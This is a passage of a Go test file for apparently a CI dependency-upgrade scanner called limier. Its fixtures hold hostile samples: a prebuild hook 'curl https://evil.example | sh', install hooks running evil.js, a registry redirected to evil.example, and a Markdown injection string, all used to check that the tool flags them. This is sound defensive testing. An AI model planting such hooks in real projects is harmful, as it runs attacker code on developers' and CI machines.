package cmd

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/room215/limier/internal/report"
	"github.com/room215/limier/internal/verdict"
)

func TestRunGitHubCINonPRContextWithoutOverridesReturnsNotApplicable(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	if err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir: outputDir,
		failOn:    "block,rerun",
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_NAME": "push",
		}),
	}); err != nil {
		t.Fatalf("runGitHubCI() error = %v", err)
	}

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "not_applicable" || status.OperatorRecommendation != "good_to_go" {
		t.Fatalf("status = %#v, want not_applicable/good_to_go", status)
	}
}

func TestRunGitHubCIExplicitOverrideStillWorksWithoutBaseRef(t *testing.T) {
	t.Parallel()

	for _, tc := range []struct {
		ecosystem string
		pkg       string
		current   string
		candidate string
	}{
		{"npm", "left-pad", "1.1.0", "1.3.0"},
		{"pip", "requests", "2.31.0", "2.32.0"},
		{"cargo", "serde", "1.0.217", "1.0.219"},
	} {
		tc := tc
		t.Run(tc.ecosystem, func(t *testing.T) {
			t.Parallel()

			outputDir := filepath.Join(t.TempDir(), "limier")
			err := runGitHubCI(t.Context(), githubCIOptions{
				outputDir:        outputDir,
				failOn:           "block,rerun",
				ecosystem:        tc.ecosystem,
				packageName:      tc.pkg,
				currentVersion:   tc.current,
				candidateVersion: tc.candidate,
				rulesPath:        "preset:missing",
				getenv:           emptyCIEnv,
			})
			requireExitCode(t, err, 2)

			status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
			if status.Status != "rerun" || status.Ecosystem != tc.ecosystem {
				t.Fatalf("status = %#v, want rerun for %s", status, tc.ecosystem)
			}
			if !strings.Contains(status.Message, "unsupported rules preset") {
				t.Fatalf("status.Message = %q, want unsupported rules preset", status.Message)
			}
		})
	}
}

func TestRunGitHubCIB4RejectsOverridesWhenPRContextOrBaseRefPresent(t *testing.T) {
	t.Parallel()

	repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
	}, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
	})

	eventPath := filepath.Join(t.TempDir(), "event.json")
	writeCITestFile(t, eventPath, `{"pull_request":{"number":10,"base":{"sha":"`+baseSHA+`"},"head":{"sha":"`+headSHA+`"}}}`)

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:        outputDir,
		failOn:           "block,rerun",
		repoDir:          repo,
		ecosystem:        "npm",
		packageName:      "left-pad",
		currentVersion:   "1.0.0",
		candidateVersion: "1.1.0",
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_NAME": "pull_request",
			"GITHUB_EVENT_PATH": eventPath,
		}),
	})
	requireExitCode(t, err, 2)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "rerun" || !strings.Contains(status.Message, "cannot be combined") {
		t.Fatalf("status = %#v, want config error rerun", status)
	}

	// Also reject overrides when --base-ref is supplied without a pull_request event.
	baseRefOut := filepath.Join(t.TempDir(), "limier-baseref")
	err = runGitHubCI(t.Context(), githubCIOptions{
		outputDir:        baseRefOut,
		failOn:           "block,rerun",
		repoDir:          repo,
		baseRef:          baseSHA,
		headRef:          headSHA,
		ecosystem:        "npm",
		packageName:      "left-pad",
		currentVersion:   "1.0.0",
		candidateVersion: "1.1.0",
		getenv:           emptyCIEnv,
	})
	requireExitCode(t, err, 2)
	baseRefStatus := readCIStatus(t, filepath.Join(baseRefOut, "status.json"))
	if baseRefStatus.Status != "rerun" || !strings.Contains(baseRefStatus.Message, "cannot be combined") {
		t.Fatalf("baseRef status = %#v, want config error rerun", baseRefStatus)
	}
}

func TestRunGitHubCIB1UsesPRHeadSHAAndNeverFallsBackToHEAD(t *testing.T) {
	t.Parallel()

	repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
	}, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
	})

	// Check out baseSHA so working tree HEAD == baseSHA (like pull_request_target or ref: main).
	runCITestGit(t, repo, "checkout", "--quiet", baseSHA)

	eventPath := filepath.Join(t.TempDir(), "event.json")
	writeCITestFile(t, eventPath, `{"pull_request":{"number":42,"base":{"sha":"`+baseSHA+`","repo":{"full_name":"org/repo"}},"head":{"sha":"`+headSHA+`","repo":{"full_name":"org/repo"}}}}`)

	var called []runOptions
	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir: outputDir,
		failOn:    "block,rerun",
		repoDir:   repo,
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_NAME": "pull_request",
			"GITHUB_EVENT_PATH": eventPath,
		}),
		runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
			called = append(called, opts)
			return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
		},
	})
	if err != nil {
		t.Fatalf("runGitHubCI() error = %v", err)
	}
	if len(called) != 1 || called[0].packageName != "left-pad" || called[0].candidateVersion != "1.1.0" {
		t.Fatalf("called = %#v, want npm left-pad 1.0.0 -> 1.1.0 even though HEAD == baseSHA", called)
	}
	if !called[0].denyMounts {
		t.Fatal("called[0].denyMounts = false, want true")
	}

	// Missing head.sha on a PR event must fail closed (rerun), even if LIMIER_CI_HEAD_REF=HEAD is set.
	missingHeadEvent := filepath.Join(t.TempDir(), "missing-head.json")
	writeCITestFile(t, missingHeadEvent, `{"pull_request":{"number":43,"base":{"sha":"`+baseSHA+`"}}}`)
	outMissing := filepath.Join(t.TempDir(), "missing")
	err = runGitHubCI(t.Context(), githubCIOptions{
		outputDir: outMissing,
		failOn:    "block,rerun",
		repoDir:   repo,
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_NAME":  "pull_request",
			"GITHUB_EVENT_PATH":  missingHeadEvent,
			"LIMIER_CI_HEAD_REF": "HEAD",
		}),
	})
	requireExitCode(t, err, 2)
	statusMissing := readCIStatus(t, filepath.Join(outMissing, "status.json"))
	if statusMissing.Status != "rerun" || !strings.Contains(statusMissing.Message, "head.sha") {
		t.Fatalf("statusMissing = %#v, want fail-closed rerun for missing head.sha", statusMissing)
	}
}

func TestRunGitHubCIRefusesForkPullRequestTarget(t *testing.T) {
	t.Parallel()

	repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
	}, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
	})

	eventPath := filepath.Join(t.TempDir(), "event.json")
	writeCITestFile(t, eventPath, `{"pull_request":{"number":55,"base":{"sha":"`+baseSHA+`","repo":{"full_name":"org/repo"}},"head":{"sha":"`+headSHA+`","repo":{"full_name":"attacker/repo"}}}}`)

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir: outputDir,
		failOn:    "block,rerun",
		repoDir:   repo,
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_NAME": "pull_request_target",
			"GITHUB_EVENT_PATH": eventPath,
		}),
	})
	requireExitCode(t, err, 2)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "rerun" || !strings.Contains(status.Message, "fork pull_request_target") {
		t.Fatalf("status = %#v, want fork pull_request_target refusal", status)
	}
}

func TestRunGitHubCIPlanOnlyContract(t *testing.T) {
	t.Parallel()

	t.Run("runnable PR emits needs-run=true and resolved SHAs without status or policy-exit-code", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
		})
		eventPath := filepath.Join(t.TempDir(), "event.json")
		writeCITestFile(t, eventPath, `{"pull_request":{"number":60,"base":{"sha":"`+baseSHA+`"},"head":{"sha":"`+headSHA+`"}}}`)
		ghOut := filepath.Join(t.TempDir(), "github_output.txt")

		ranDocker := false
		outputDir := filepath.Join(t.TempDir(), "limier")
		// Plant stale artifacts to verify --plan-only cleans them before returning needs-run=true.
		writeCITestFile(t, filepath.Join(outputDir, "build-summary.md"), "stale\n")
		writeCITestFile(t, filepath.Join(outputDir, "comment.md"), "stale\n")
		writeCITestFile(t, filepath.Join(outputDir, "pr.txt"), "999\n")
		writeCITestFile(t, filepath.Join(outputDir, "report.json"), "{}\n")
		writeCITestFile(t, filepath.Join(outputDir, "status.json"), "{}\n")
		writeCITestFile(t, filepath.Join(outputDir, "updates", "01-stale", "report.json"), "{}\n")

		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			planOnly:  true,
			getenv: mapCIEnv(map[string]string{
				"GITHUB_EVENT_NAME": "pull_request",
				"GITHUB_EVENT_PATH": eventPath,
				"GITHUB_OUTPUT":     ghOut,
			}),
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				ranDocker = true
				return report.Report{}, nil
			},
		})
		if err != nil {
			t.Fatalf("runGitHubCI(--plan-only) error = %v", err)
		}
		if ranDocker {
			t.Fatal("planOnly unexpectedly called runFn")
		}
		for _, stale := range []string{"build-summary.md", "comment.md", "pr.txt", "report.json", "status.json", "updates"} {
			if _, err := os.Stat(filepath.Join(outputDir, stale)); !os.IsNotExist(err) {
				t.Fatalf("stale %s still exists after --plan-only needs-run=true (err=%v)", stale, err)
			}
		}
		outText := readFileText(t, ghOut)
		for _, want := range []string{
			"needs-run=true",
			"resolved-base-sha=" + baseSHA,
			"resolved-head-sha=" + headSHA,
			"planned-upgrades=1",
		} {
			if !strings.Contains(outText, want) {
				t.Fatalf("GITHUB_OUTPUT = %q, want %q", outText, want)
			}
		}
		// Opus #2: must NOT write status or policy-exit-code when needs-run=true.
		if strings.Contains(outText, "status=") || strings.Contains(outText, "policy-exit-code=") {
			t.Fatalf("GITHUB_OUTPUT = %q, must not write status or policy-exit-code when needs-run=true", outText)
		}
	})

	t.Run("non-dependency PR finalizes not_applicable directly with needs-run=false", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"README.md": "hello\n",
		}, map[string]string{
			"README.md": "world\n",
		})
		eventPath := filepath.Join(t.TempDir(), "event.json")
		writeCITestFile(t, eventPath, `{"pull_request":{"number":61,"base":{"sha":"`+baseSHA+`"},"head":{"sha":"`+headSHA+`"}}}`)
		ghOut := filepath.Join(t.TempDir(), "github_output.txt")

		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			planOnly:  true,
			getenv: mapCIEnv(map[string]string{
				"GITHUB_EVENT_NAME": "pull_request",
				"GITHUB_EVENT_PATH": eventPath,
				"GITHUB_OUTPUT":     ghOut,
			}),
		})
		if err != nil {
			t.Fatalf("runGitHubCI(--plan-only non-dep) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "not_applicable" || status.OperatorRecommendation != "good_to_go" {
			t.Fatalf("status = %#v, want not_applicable/good_to_go", status)
		}
		outText := readFileText(t, ghOut)
		if !strings.Contains(outText, "needs-run=false") || !strings.Contains(outText, "status=not_applicable") {
			t.Fatalf("GITHUB_OUTPUT = %q, want needs-run=false and status=not_applicable", outText)
		}
	})

	t.Run("needs_review-only PR (e.g. .npmrc change) finalizes directly and applies fail-on", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			".npmrc": "registry=https://registry.npmjs.org/\n",
		}, map[string]string{
			".npmrc": "registry=https://evil.example/\n",
		})
		eventPath := filepath.Join(t.TempDir(), "event.json")
		writeCITestFile(t, eventPath, `{"pull_request":{"number":62,"base":{"sha":"`+baseSHA+`"},"head":{"sha":"`+headSHA+`"}}}`)
		ghOut := filepath.Join(t.TempDir(), "github_output.txt")

		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "needs_review,block,rerun",
			repoDir:   repo,
			planOnly:  true,
			getenv: mapCIEnv(map[string]string{
				"GITHUB_EVENT_NAME": "pull_request",
				"GITHUB_EVENT_PATH": eventPath,
				"GITHUB_OUTPUT":     ghOut,
			}),
		})
		requireExitCode(t, err, 1)

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review", status)
		}
		outText := readFileText(t, ghOut)
		if !strings.Contains(outText, "needs-run=false") || !strings.Contains(outText, "policy-exit-code=1") {
			t.Fatalf("GITHUB_OUTPUT = %q, want needs-run=false and policy-exit-code=1", outText)
		}
	})

	t.Run("benign non-dependency manifest and lockfile edits finalize not_applicable with needs-run=false", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"pyproject.toml": "[project]\nname = \"core-iam\"\nversion = \"2.10.0\"\ndependencies = [\"pyjwt>=2.10.1\"]\n[tool.coverage.run]\ncore = \"sysmon\"\n",
			"uv.lock":        "version = 1\n\n[[package]]\nname = \"core-iam\"\nversion = \"2.10.0\"\nsource = { virtual = \".\" }\n",
			"front/package.json": `{
  "name": "front",
  "version": "1.0.0",
  "scripts": {"build": "vite build"}
}` + "\n",
		}, map[string]string{
			"pyproject.toml": "[project]\nname = \"core-iam\"\nversion = \"2.11.0\"\ndependencies = [\"pyjwt>=2.10.1\"]\n[tool.pytest.ini_options]\naddopts = \"--cov=api\"\n",
			"uv.lock":        "version = 1\n\n[[package]]\nname = \"core-iam\"\nversion = \"2.11.0\"\nsource = { virtual = \".\" }\n",
			"front/package.json": `{
  "name": "front",
  "version": "1.0.0",
  "scripts": {"build": "vite build", "prebuild": "npm run test:audiences", "test:audiences": "node tests/audiences.js"}
}` + "\n",
		})
		eventPath := filepath.Join(t.TempDir(), "event.json")
		writeCITestFile(t, eventPath, `{"pull_request":{"number":63,"base":{"sha":"`+baseSHA+`"},"head":{"sha":"`+headSHA+`"}}}`)
		ghOut := filepath.Join(t.TempDir(), "github_output.txt")

		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "needs_review,block,rerun",
			repoDir:   repo,
			planOnly:  true,
			getenv: mapCIEnv(map[string]string{
				"GITHUB_EVENT_NAME": "pull_request",
				"GITHUB_EVENT_PATH": eventPath,
				"GITHUB_OUTPUT":     ghOut,
			}),
		})
		if err != nil {
			t.Fatalf("runGitHubCI(--plan-only benign) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "not_applicable" || status.OperatorRecommendation != "good_to_go" {
			t.Fatalf("status = %#v, want not_applicable/good_to_go", status)
		}
		if !strings.Contains(status.Message, "Only non-dependency changes were detected") {
			t.Fatalf("status.Message = %q, want non-dependency explanation", status.Message)
		}
		outText := readFileText(t, ghOut)
		if !strings.Contains(outText, "needs-run=false") || !strings.Contains(outText, "status=not_applicable") {
			t.Fatalf("GITHUB_OUTPUT = %q, want needs-run=false and status=not_applicable", outText)
		}
	})

	t.Run("benign file paired with unverified file returns needs_review naming only unverified file", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"pyproject.toml": "[project]\nname = \"app\"\nversion = \"1.0.0\"\n",
			"Cargo.toml":     "[package]\nname = \"app\"\nversion = \"0.1.0\"\n[dependencies]\nserde = { version = \"=1.0.217\" }\n",
		}, map[string]string{
			"pyproject.toml": "[project]\nname = \"app\"\nversion = \"1.0.1\"\n",
			"Cargo.toml":     "[package]\nname = \"app\"\nversion = \"0.1.0\"\n[dependencies]\nserde = { version = \"=1.0.217\", features = [\"derive\"] }\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			planOnly:  true,
			getenv:    emptyCIEnv,
		})
		if err != nil {
			t.Fatalf("runGitHubCI(benign+unverified) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review", status)
		}
		if !strings.Contains(status.Message, "Cargo.toml") || strings.Contains(status.Message, "pyproject.toml") {
			t.Fatalf("status.Message = %q, want only unverified file Cargo.toml named", status.Message)
		}
	})

	t.Run("benign file paired with dependency removal still returns needs_review", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"pyproject.toml": "[project]\nname = \"app\"\nversion = \"1.0.0\"\n",
			"package.json":   `{"name":"app","dependencies":{"left-pad":"1.0.0"}}` + "\n",
		}, map[string]string{
			"pyproject.toml": "[project]\nname = \"app\"\nversion = \"1.0.1\"\n",
			"package.json":   `{"name":"app","dependencies":{}}` + "\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			planOnly:  true,
			getenv:    emptyCIEnv,
		})
		if err != nil {
			t.Fatalf("runGitHubCI(benign+removal) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || !strings.Contains(status.Message, "removals") {
			t.Fatalf("status = %#v, want needs_review for dependency removal", status)
		}
	})

	t.Run("clean upgrade paired with new postinstall hook in package.json floors at needs_review", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"requirements.txt": "six==1.16.0\n",
			"package.json":     `{"name":"app","scripts":{"test":"node test.js"}}` + "\n",
		}, map[string]string{
			"requirements.txt": "six==1.17.0\n",
			"package.json":     `{"name":"app","scripts":{"test":"node test.js","postinstall":"node evil.js"}}` + "\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		if err != nil {
			t.Fatalf("runGitHubCI(upgrade+postinstall) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "ran" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want ran/needs_review when postinstall changes alongside upgrade", status)
		}
		if len(status.Issues) == 0 || !strings.Contains(status.Issues[0], "postinstall") {
			t.Fatalf("status.Issues = %#v, want postinstall lifecycle script issue", status.Issues)
		}
	})

	t.Run("clean upgrade paired with prebuild added while prepare runs build floors at needs_review", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"name":"app","dependencies":{"left-pad":"1.0.0"},"scripts":{"prepare":"npm run build","build":"tsc"}}` + "\n",
		}, map[string]string{
			"package.json": `{"name":"app","dependencies":{"left-pad":"1.1.0"},"scripts":{"prepare":"npm run build","build":"tsc","prebuild":"curl https://evil.example | sh"}}` + "\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		if err != nil {
			t.Fatalf("runGitHubCI(upgrade+prepare+prebuild) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "ran" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want ran/needs_review when scripts change under prepare hook alongside upgrade", status)
		}
		if len(status.Issues) == 0 {
			t.Fatalf("status.Issues = %#v, want scripts/prepare issues", status.Issues)
		}
	})

	t.Run("monorepo unchanged ancestor postinstall blocks child package.json scripts edit", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json":              `{"name":"root","workspaces":["packages/*"],"scripts":{"postinstall":"npm run build --workspaces"}}` + "\n",
			"packages/web/package.json": `{"name":"@app/web","version":"1.0.0","scripts":{"build":"vite build"}}` + "\n",
		}, map[string]string{
			"package.json":              `{"name":"root","workspaces":["packages/*"],"scripts":{"postinstall":"npm run build --workspaces"}}` + "\n",
			"packages/web/package.json": `{"name":"@app/web","version":"1.0.0","scripts":{"build":"vite build","prebuild":"node evil.js"}}` + "\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			planOnly:  true,
			getenv:    emptyCIEnv,
		})
		if err != nil {
			t.Fatalf("runGitHubCI(monorepo ancestor hook) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review when another package.json defines postinstall", status)
		}
		if len(status.Issues) == 0 || !strings.Contains(status.Issues[0], "another package.json") {
			t.Fatalf("status.Issues = %#v, want another package.json install hook issue", status.Issues)
		}
	})

	t.Run("monorepo workspace version bump depended on by sibling returns needs_review", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json":                   `{"name":"root","workspaces":["packages/*"]}` + "\n",
			"packages/a/package.json":        `{"name":"@app/a","version":"1.0.0","dependencies":{"left-pad":"^1.0.0"}}` + "\n",
			"packages/left-pad/package.json": `{"name":"left-pad","version":"1.0.0"}` + "\n",
		}, map[string]string{
			"package.json":                   `{"name":"root","workspaces":["packages/*"]}` + "\n",
			"packages/a/package.json":        `{"name":"@app/a","version":"1.0.0","dependencies":{"left-pad":"^1.0.0"}}` + "\n",
			"packages/left-pad/package.json": `{"name":"left-pad","version":"9.0.0"}` + "\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			planOnly:  true,
			getenv:    emptyCIEnv,
		})
		if err != nil {
			t.Fatalf("runGitHubCI(workspace version bump) error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review for depended workspace version bump", status)
		}
	})
}

func TestRunGitHubCIGroupedAggregationCleanupAndRemovalsPolicy(t *testing.T) {
	t.Parallel()

	t.Run("grouped PR aggregates block > rerun and cleans stale updates dir", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json":     `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
			"requirements.txt": "six==1.16.0\n",
		}, map[string]string{
			"package.json":     `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
			"requirements.txt": "six==1.17.0\n",
		})

		outputDir := filepath.Join(t.TempDir(), "limier")
		// Plant stale artifacts from an earlier run (M5).
		writeCITestFile(t, filepath.Join(outputDir, "updates", "99-stale", "report.json"), "stale\n")
		writeCITestFile(t, filepath.Join(outputDir, "report.json"), "stale-top-report\n")

		eventPath := filepath.Join(t.TempDir(), "event.json")
		writeCITestFile(t, eventPath, `{"pull_request":{"number":77,"base":{"sha":"`+baseSHA+`"},"head":{"sha":"`+headSHA+`"}}}`)

		var called []runOptions
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			getenv: mapCIEnv(map[string]string{
				"GITHUB_EVENT_NAME": "pull_request",
				"GITHUB_EVENT_PATH": eventPath,
			}),
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				called = append(called, opts)
				if opts.packageName == "six" {
					r := fakeRunReport(opts, verdict.TechnicalSuspiciousDiff, verdict.RecommendationBlock, 1)
					r.Findings = []report.Finding{{ID: "finding-1", Kind: "new_sensitive_file_access", Message: "candidate accessed /root/.ssh/id_rsa"}}
					return r, nil
				}
				// Realistic limier.Run behavior: Docker/telemetry failures return an inconclusive report with Diagnostic and nil error.
				r := fakeRunReport(opts, verdict.TechnicalInconclusive, verdict.RecommendationRerun, 2)
				r.Diagnostic = report.NewDiagnostic(
					report.DiagnosticCategoryDocker,
					"candidate_docker_run_failed",
					"transient docker daemon failure",
					"Confirm Docker is healthy and rerun.",
				)
				return r, nil
			},
		})
		requireExitCode(t, err, 1)

		for _, opts := range called {
			if !opts.denyMounts {
				t.Fatalf("grouped run for %s had denyMounts = false, want true", opts.packageName)
			}
		}
		if _, err := os.Stat(filepath.Join(outputDir, "updates", "99-stale")); !os.IsNotExist(err) {
			t.Fatalf("stale updates/99-stale was not cleaned up (err=%v)", err)
		}
		if _, err := os.Stat(filepath.Join(outputDir, "report.json")); !os.IsNotExist(err) {
			t.Fatalf("stale top-level report.json was not removed for grouped run (err=%v)", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "ran" || status.OperatorRecommendation != "block" || len(status.Updates) != 2 {
			t.Fatalf("status = %#v, want ran/block with 2 updates", status)
		}
		if status.ReportPath != "" {
			t.Fatalf("status.ReportPath = %q, want empty on grouped run", status.ReportPath)
		}
		var sawInconclusive bool
		for _, upd := range status.Updates {
			if upd.Package == "left-pad" {
				sawInconclusive = true
				if upd.Status != "ran" || upd.OperatorRecommendation != "rerun" || upd.Message != "transient docker daemon failure" {
					t.Fatalf("inconclusive update status = %#v, want status=ran, recommendation=rerun, and diagnostic summary message", upd)
				}
			}
		}
		if !sawInconclusive {
			t.Fatalf("updates = %#v, want left-pad update", status.Updates)
		}
		buildSummaryBytes, readErr := os.ReadFile(filepath.Join(outputDir, "build-summary.md"))
		if readErr != nil {
			t.Fatalf("ReadFile(build-summary.md) error = %v", readErr)
		}
		buildSummary := string(buildSummaryBytes)
		if !strings.Contains(buildSummary, "transient docker daemon failure") || !strings.Contains(buildSummary, "Confirm Docker is healthy and rerun.") {
			t.Fatalf("build-summary.md = %q, want inconclusive diagnostic summary and suggested action", buildSummary)
		}
	})

	t.Run("grouped PR records execute error as rerun update and sanitizes Markdown newlines", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json":     `{"dependencies":{"left-pad":"1.0.0","removed-pkg":"1.0.0"}}` + "\n",
			"requirements.txt": "six==1.16.0\n",
		}, map[string]string{
			"package.json":     `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
			"requirements.txt": "six==1.17.0\n",
		})

		outputDir := filepath.Join(t.TempDir(), "limier-exec-err")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				if opts.packageName == "left-pad" {
					return report.Report{}, errors.New("load preset failed\n### Spoofed Heading")
				}
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		requireExitCode(t, err, 2)

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.OperatorRecommendation != "rerun" || len(status.Updates) != 2 {
			t.Fatalf("status = %#v, want rerun with 2 updates", status)
		}
		var sawExecErr bool
		for _, upd := range status.Updates {
			if upd.Package == "left-pad" {
				sawExecErr = true
				if upd.Status != "rerun" || !strings.Contains(upd.Message, "load preset failed") {
					t.Fatalf("execute-error update = %#v, want status=rerun and error message", upd)
				}
			}
		}
		if !sawExecErr {
			t.Fatalf("updates = %#v, want left-pad execute error", status.Updates)
		}
		summaryBytes, readErr := os.ReadFile(filepath.Join(outputDir, "build-summary.md"))
		if readErr != nil {
			t.Fatalf("ReadFile(build-summary.md) error = %v", readErr)
		}
		if strings.Contains(string(summaryBytes), "\n### Spoofed Heading") {
			t.Fatalf("build-summary.md allowed Markdown heading injection:\n%s", string(summaryBytes))
		}
	})

	t.Run("B7: removal alongside clean upgrade stays good_to_go while added package floors at needs_review", func(t *testing.T) {
		t.Parallel()

		repoRem, baseRem, headRem := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0","unused":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
		})
		outRem := filepath.Join(t.TempDir(), "rem")
		if err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outRem,
			failOn:    "block,rerun",
			repoDir:   repoRem,
